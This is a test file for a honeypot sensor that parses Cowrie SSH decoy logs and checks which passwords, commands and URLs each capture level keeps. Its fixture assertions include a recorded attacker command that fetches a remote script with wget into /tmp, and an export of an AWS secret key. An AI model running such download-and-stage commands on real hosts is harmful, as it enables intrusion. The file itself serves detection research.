"""An SSH decoy's sign-in and session, read from Cowrie's JSON log (cowrie.py). The fixture is a session recorded
from Cowrie 3.1 through the sensor's relay (paramiko client: a refused and an accepted sign-in, four commands)."""
import asyncio
import json
import socket
from pathlib import Path

from deceptionfield import cowrie
from deceptionfield import sensor as sensor_module
from deceptionfield.contracts import Event

SESSION = (Path(__file__).parent / "fixtures" / "cowrie" / "session.json").read_text().splitlines()


def free_port():
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return probe.getsockname()[1]


def logged(port):
    """The fixture's lines as Cowrie would log them for a connection from `port`."""
    return "".join(json.dumps({**json.loads(line), "src_port": port}) + "\n" for line in SESSION)


async def fake_cowrie(log):
    """A Cowrie stand-in: sends a version line, and on the client's close logs the fixture session for the port
    the connection came from."""
    async def serve(reader, writer):
        writer.write(b"SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u3\r\n")
        await writer.drain()
        while await reader.read(4096):
            pass
        with log.open("a") as out:
            out.write(logged(writer.get_extra_info("peername")[1]))
        writer.close()
    server = await asyncio.start_server(serve, "127.0.0.1", 0)
    return server, server.sockets[0].getsockname()[1]


def run_session(tmp_path, level, write_log=True):
    log = tmp_path / "cowrie.json"
    log.write_text('{"eventid": "cowrie.session.connect", "session": "older", "src_port": 1}\n')

    async def run():
        server, port = await fake_cowrie(log) if write_log else (None, None)
        if not write_log:
            server = await asyncio.start_server(lambda r, w: w.close(), "127.0.0.1", 0)
            port = server.sockets[0].getsockname()[1]
        listen = free_port()
        manifest = {"schema_version": 1, "site": "north", "sensor": "build", "assets": {}, "placements": [],
                    "listeners": [{"id": "ssh", "protocol": "ssh", "port": listen}]}
        engine = sensor_module.Engine({"spool": f"{level}.db", "cowrie_host": "127.0.0.1", "cowrie_port": port,
                                       "cowrie_log": str(log)}, tmp_path)
        await engine.reconcile({"manifest": manifest, "revision": 1, "detail": 2, "capture": level})
        reader, writer = await asyncio.open_connection("127.0.0.1", listen)
        writer.write(b"SSH-2.0-paramiko_5.1.0\r\n")
        await writer.drain()
        await reader.readline()
        writer.close()
        for _ in range(60):
            rows = engine.spool.db.execute("SELECT body FROM pending").fetchall()
            if rows:
                break
            await asyncio.sleep(0.1)
        await engine.reconcile({"manifest": None, "revision": 1})
        server.close()
        return [Event.model_validate(json.loads(row[0])) for row in rows]

    return asyncio.run(run())


def test_research_capture_keeps_the_password_commands_and_urls(tmp_path):
    [event] = run_session(tmp_path, "research")
    detail = event.detail
    assert detail.stream.client_version == "SSH-2.0-paramiko_5.1.0"
    assert detail.credential.method == "ssh" and detail.credential.username == "root"
    assert detail.credential.password == "Summer2024!" and detail.credential.shape.mask == "Ullllldddds"
    assert detail.session.logged_in is True
    assert detail.session.commands == ["uname -a", "export AWS_SECRET_ACCESS_KEY=[redacted] ; id",
                                       "wget http://203.0.113.9/x.sh -O /tmp/x.sh", "exit"]
    assert detail.session.urls == ["http://203.0.113.9/x.sh"]
    assert detail.stream.facts == {"logins": "1", "logged_in": "yes", "commands": "4",
                                   "hassh": "4c94058d5e9e31659879f79fd5b46084"}
    assert detail.stream.tool_fp == "5a4ba0d83a20b710"
    assert "abcdEFGH1234" not in event.model_dump_json()


def test_standard_capture_keeps_the_user_name_and_counts_only(tmp_path):
    [event] = run_session(tmp_path, "standard")
    assert event.detail.credential.username == "root" and event.detail.credential.password is None
    assert event.detail.credential.password_length == 11
    assert event.detail.session is None
    assert event.detail.stream.facts["commands"] == "4"
    assert "uname" not in event.model_dump_json()


def test_without_a_logged_session_the_relay_is_still_recorded(tmp_path):
    [event] = run_session(tmp_path, "research", write_log=False)
    assert event.detail.credential is None and event.detail.session is None
    assert event.detail.stream.client_version == "SSH-2.0-paramiko_5.1.0"


def test_the_log_is_read_from_where_it_ended_and_again_after_rotation(tmp_path):
    path = tmp_path / "cowrie.json"
    path.write_text(logged(4000))
    log = cowrie.Log(path)

    async def take(port):
        return await log.session(port, wait=0.2)

    assert asyncio.run(take(4000)) is None  # Logged before the sensor started.
    path.rename(tmp_path / "cowrie.json.2026-12-19")  # Cowrie rotates daily: a new file, read from its start.
    path.write_text("not json\n" + logged(4001))
    events = asyncio.run(take(4001))
    assert [e["eventid"] for e in events][0] == "cowrie.session.connect" and events[-1]["eventid"] == "cowrie.session.closed"
    assert "cowrie.client.size" not in {e["eventid"] for e in events}
    assert asyncio.run(take(4001)) is None  # Taken once.


def test_the_detail_holds_no_more_than_the_contract_allows():
    events = [json.loads(line) for line in SESSION]
    many = [{**events[6], "input": f"echo {n} http://198.51.100.{n % 250}/p{n}"} for n in range(500)]
    stream = cowrie.detail(events[:6] + many + events[-1:], {"v": 2, "stream": {"bytes_in": 1, "bytes_out": 1,
                                                                              "duration_ms": 1}}, True)
    detail = Event.model_validate({"version": 1, "id": "7f0e0d4c-62a3-4f0b-9c39-4a3a8d3f6f11", "revision": 1,
                                   "listener": "ssh", "peer": "198.51.100.1", "placement": None, "action": "connect",
                                   "outcome": "accepted", "observed": "2026-12-20T10:51:43+00:00",
                                   "detail": stream}).detail
    assert len(detail.session.commands) == 64 and len(detail.session.urls) == 16
